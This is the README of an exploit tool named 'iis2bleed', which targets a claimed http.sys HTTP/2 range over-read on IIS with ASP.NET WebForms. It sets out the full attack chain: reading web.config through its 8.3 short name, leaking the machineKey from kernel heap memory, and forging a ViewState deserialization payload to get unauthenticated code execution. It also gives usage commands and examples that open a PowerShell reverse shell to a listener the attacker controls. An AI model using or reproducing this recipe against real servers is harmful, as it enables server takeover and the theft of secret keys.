# iis2bleed - CVE-2026-145705

HTTP/2 range over-read in http.sys leaks web.config from kernel memory, then forges ViewState for unauthenticated RCE on IIS/.NET Framework.

Discovered by [Pietro Foroni](https://iis2bleed.com) (HWG Sababa). Full technical write-up at [iis2bleed.com](https://iis2bleed.com).

## Affected Systems

- Windows Server 2022, Windows Server 2025, Windows 11 24H2+
- IIS with ASP.NET Framework 4.x (WebForms)
- HTTP/2 enabled (default on HTTPS)
- http.sys builds prior to 10.0.26100.34029 (December 2026 patch)

## Vulnerability

`UlPrepareParsedHeaderRangeResponse` in http.sys copies the range count into a local variable **before** `UlAdjustRangesToContentSize` drops unsatisfiable ranges and decrements `Request->RangeCount`. The builder loop walks the stale count, processing a vacated slot whose Length field still holds `HTTP_BYTE_RANGE_TO_EOF`. `UlpDuplicateChunkRange` produces a part that reads past the file buffer into adjacent heap memory.

The over-read only triggers on the **cache-miss path** (HTTP/2 and HTTP/3). The HTTP/1.1 sibling function `UlPrepareCacheMissRangeResponse` reads the count after adjustment and is not affected. Requests served from the http.sys kernel cache use a separate code path that is also not affected. A query string on the URL forces a cache miss while IIS still serves the file from its user-mode file cache.

## Attack Chain

1. **Cache static file** -- Two GET requests over HTTP/1.1 populate the IIS user-mode file cache.
2. **Cache web.config via 8.3 name** -- `GET /WEB~1.CON` caches the file content. IIS request filtering blocks `web.config` by name and `.config` by extension, but not the 8.3 short name alias. The request returns 404, but the file data is now in the heap.
3. **HTTP/2 range over-read** -- `Range: bytes=<filesize>-,<offset>-` with a cache-busting query string. The first range is unsatisfiable and gets dropped. The stale second slot reads past the file buffer into the adjacent cached web.config.
4. **Extract machineKey** -- Parse `validationKey` and `decryptionKey` from the leaked bytes.
5. **Forge ViewState** -- Build a TypeConfuseDelegate BinaryFormatter payload, sign with the leaked validationKey using the algorithm from web.config (SHA1, SHA256, SHA384, SHA512) and the page's `__VIEWSTATEGENERATOR` as modifier.
6. **POST to .aspx page** -- ASP.NET deserializes the ViewState before page logic runs. TypeConfuseDelegate calls `Process.Start` with attacker-controlled arguments.

## Safety Notes

- Files under 4 KB can trigger bugcheck 0x3B (BSOD). The script refuses files smaller than 4096 bytes.
- Fragment-cached responses can trigger bugcheck 0x12E. Only use static files as the vehicle.
- The over-read is bounded by the vehicle file size. Larger vehicles leak more heap.

## Usage

```
pip3 install -r requirements.txt
python3 iis2bleed.py <target> --lhost <your-ip> --lport <port>
```

The script:
1. Auto-detects a suitable static file as the over-read vehicle (or use `-v`)
2. Caches web.config via the 8.3 short name trick
3. Leaks machineKey through HTTP/2 range over-read
4. Parses `validationKey`, `validation` algorithm, and `targetFramework` from the leak
5. Extracts `__VIEWSTATEGENERATOR` from the target page
6. Forges a ViewState payload with the correct algorithm (downloads ysoserial.exe if not present)
7. Sends a reverse shell via PowerShell

### Options

```
positional arguments:
  target              Target hostname or IP

options:
  --lhost LHOST       Listener IP for reverse shell
  --lport LPORT       Listener port for reverse shell (default: 4444)
  -p, --port PORT     Target HTTPS port (default: 443)
  -v, --vehicle PATH  Static file for over-read vehicle (auto-detected if omitted)
  --page PATH         Target .aspx page for ViewState POST (default: /default.aspx)
  --leak-only         Only leak machineKey, skip RCE
  --cmd CMD           Custom command instead of reverse shell
  --alg ALG           Force validation algorithm (SHA1, SHA256, etc.)
  --validation-key    Skip leak, provide validationKey directly
  --decryption-key    Skip leak, provide decryptionKey directly
```

### Supported Configurations

| Attribute | Supported Values |
|-----------|-----------------|
| `validation` | SHA1, HMACSHA256, HMACSHA384, HMACSHA512, SHA256, SHA384, SHA512 |
| `targetFramework` | 4.0 (legacy), 4.5+ (requires ysoserial.exe) |
| `viewStateEncryptionMode` | Auto, Never (Always = detected with warning) |

### Examples

```bash
# Reverse shell
python3 iis2bleed.py 10.10.10.5 --lhost 10.10.14.3 --lport 9001

# Leak machineKey only
python3 iis2bleed.py 10.10.10.5 --leak-only

# Custom command
python3 iis2bleed.py 10.10.10.5 --cmd "whoami > c:\users\public\proof.txt"
```

## References

- [iis2bleed.com](https://iis2bleed.com) -- Full technical analysis and affected build table
- CVE-2026-145705 -- Microsoft Security Advisory
